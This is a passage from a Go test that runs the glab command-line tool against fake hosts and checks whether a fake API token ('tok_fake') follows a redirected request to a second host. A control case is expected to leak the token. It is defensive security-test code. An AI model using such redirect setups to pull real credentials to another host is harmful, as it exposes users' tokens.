			testGrant(t, host, "tok_fake")
			a := newApp(newPrinter())
			a.acct.credHost = host
			asked := args
			if control {
				asked = []string{"api", "user"}
			}
			gave, elsewhere := a.glabTokenEnv(asked)
			if gave != control || elsewhere != "" {
				t.Errorf("%q control=%v: gave=%v elsewhere=%q why=%q", args, control, gave, elsewhere, a.acct.glabWhy)
			}
			mu.Lock()
			far = nil
			mu.Unlock()
			ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
			cmd := exec.CommandContext(ctx, glab, args...)
			// glab drops the port from -R, so the run without the token is pointed at the fake host the way the grant points the control.
			cmd.Dir, cmd.Env = dir, append(slices.Clone(env), append([]string{"GITLAB_API_HOST=" + host}, grantEnv("glab", args...)...)...)
			out, _ := cmd.CombinedOutput() // what the other host saw is the check, whatever glab exits with
			cancel()
			mu.Lock()
			got := slices.Clone(far)
			mu.Unlock()
			// The other host has to see the redirected request, so the run without the token got as far as the control did.
			if len(got) != 1 {
				t.Errorf("%q control=%v: the other host saw %q, want 1 request: %s", args, control, got, out)
				continue
			}
			if leaked := strings.HasSuffix(got[0], " tok_fake"); leaked != control {
				t.Errorf("%q control=%v: the other host got the token: %v, %q", args, control, leaked, got)
			}
		}
	}
}
